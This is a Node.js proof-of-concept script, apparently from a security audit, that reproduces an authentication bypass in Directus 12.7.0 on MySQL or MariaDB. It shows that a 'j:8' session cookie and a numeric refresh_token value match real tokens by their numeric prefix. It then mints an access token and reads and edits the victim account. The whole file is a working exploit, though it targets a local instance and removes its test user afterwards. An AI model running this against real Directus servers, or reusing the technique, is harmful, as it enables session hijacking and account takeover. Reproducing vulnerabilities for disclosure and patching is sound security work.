// Runs against a local Directus 12.7.0 on MySQL or MariaDB.
//
//   DIRECTUS_URL=http://127.0.0.1:8055 node audit/repro/directus-numeric-token.mjs
const base = (process.env.DIRECTUS_URL ?? "http://127.0.0.1:8055").replace(/\/$/, "");
const email = process.env.DIRECTUS_ADMIN_EMAIL ?? "admin@example.com";
const password = process.env.DIRECTUS_ADMIN_PASSWORD ?? "AdminPass123!";
const probeEmail = "numeric-token-probe@example.com";
const probePassword = "ProbePass123!";
const staticToken = "8probe-static-token-value";

const call = async (path, init = {}) => {
  const response = await fetch(`${base}${path}`, init);
  const text = await response.text();
  let body = text;
  try {
    body = text ? JSON.parse(text) : null;
  } catch {}
  return { status: response.status, body };
};

const json = (value) => ({
  headers: { "content-type": "application/json" },
  body: JSON.stringify(value),
});

const codeOf = (result) => result.body?.errors?.[0]?.extensions?.code ?? "-";
const short = (value) => JSON.stringify(value);

const adminLogin = await call("/auth/login", {
  method: "POST",
  ...json({ email, password }),
});
if (adminLogin.status !== 200) {
  throw new Error(`admin login failed: ${adminLogin.status} ${short(adminLogin.body)}`);
}
const adminToken = adminLogin.body.data.access_token;
const admin = await call("/users/me?fields=id,role", {
  headers: { authorization: `Bearer ${adminToken}` },
});

const created = await call("/users", {
  method: "POST",
  ...json({
    email: probeEmail,
    password: probePassword,
    role: admin.body.data.role,
    status: "active",
    token: staticToken,
  }),
  headers: { authorization: `Bearer ${adminToken}`, "content-type": "application/json" },
});
console.log(`create probe user -> ${created.status} id=${created.body?.data?.id ?? "-"}`);
if (created.status !== 200) throw new Error(`create failed: ${short(created.body)}`);
const probeId = created.body.data.id;

try {
  const none = await call("/users/me?fields=id,email,status,title");
  console.log(`no cookie -> ${none.status} ${codeOf(none)}`);

  const literal = await call("/users/me?fields=id,email,status,title", {
    headers: { cookie: "directus_session_token=8" },
  });
  console.log(`cookie token=8 -> ${literal.status} ${codeOf(literal)}`);

  const numericCookie = await call("/users/me?fields=id,email,status,title", {
    headers: { cookie: "directus_session_token=j:8" },
  });
  console.log(
    `cookie token=j:8 -> ${numericCookie.status} id=${numericCookie.body?.data?.id ?? "-"} email=${numericCookie.body?.data?.email ?? "-"}`,
  );

  const cookieWrite = await call("/users/me", {
    method: "PATCH",
    headers: { cookie: "directus_session_token=j:8", "content-type": "application/json" },
    body: JSON.stringify({ title: "numeric-cookie-probe" }),
  });
  const cookieRead = await call("/users/me?fields=id,title", {
    headers: { cookie: "directus_session_token=j:8" },
  });
  console.log(
    `PATCH /users/me with j:8 -> ${cookieWrite.status} title=${cookieRead.body?.data?.title ?? "-"}`,
  );

  let login;
  let attempts = 0;
  let prefix = "";
  let numericValue = 0;
  while (!prefix && attempts < 100) {
    attempts += 1;
    login = await call("/auth/login", {
      method: "POST",
      ...json({ email: probeEmail, password: probePassword }),
    });
    if (login.status !== 200) throw new Error(`probe login failed: ${short(login.body)}`);
    const match = /^\d+/.exec(login.body.data.refresh_token);
    const value = match ? Number(match[0]) : 0;
    if (match && Number.isSafeInteger(value) && value > 0) {
      prefix = match[0];
      numericValue = value;
    }
  }
  if (!prefix) throw new Error("no numeric-leading refresh token in 100 logins");
  console.log(`probe login attempts=${attempts} refresh_token numeric prefix=${prefix}`);

  const literalRefresh = await call("/auth/refresh", {
    method: "POST",
    ...json({ refresh_token: String(numericValue) }),
  });
  console.log(
    `string refresh_token "${numericValue}" -> ${literalRefresh.status} ${codeOf(literalRefresh)}`,
  );

  const numericRefresh = await call("/auth/refresh", {
    method: "POST",
    ...json({ refresh_token: numericValue }),
  });
  const stolenToken = numericRefresh.body?.data?.access_token;
  const claims = stolenToken
    ? JSON.parse(Buffer.from(stolenToken.split(".")[1], "base64url").toString("utf8"))
    : {};
  console.log(
    `number refresh_token ${numericValue} -> ${numericRefresh.status} id=${claims.id ?? "-"} admin_access=${claims.admin_access ?? "-"}`,
  );

  const bearerRead = await call("/users/me?fields=id,email,status,title", {
    headers: { authorization: `Bearer ${stolenToken}` },
  });
  console.log(
    `GET /users/me with minted access_token -> ${bearerRead.status} id=${bearerRead.body?.data?.id ?? "-"} email=${bearerRead.body?.data?.email ?? "-"}`,
  );

  const bearerWrite = await call("/users/me", {
    method: "PATCH",
    headers: { authorization: `Bearer ${stolenToken}`, "content-type": "application/json" },
    body: JSON.stringify({ title: "numeric-refresh-probe" }),
  });
  const bearerReadBack = await call("/users/me?fields=id,title", {
    headers: { authorization: `Bearer ${stolenToken}` },
  });
  console.log(
    `PATCH /users/me with minted token -> ${bearerWrite.status} title=${bearerReadBack.body?.data?.title ?? "-"}`,
  );
  console.log(`matched probe user -> ${claims.id === probeId}`);
} finally {
  const removed = await call(`/users/${probeId}`, {
    method: "DELETE",
    headers: { authorization: `Bearer ${adminToken}` },
  });
  console.log(`cleanup probe user -> ${removed.status}`);
}
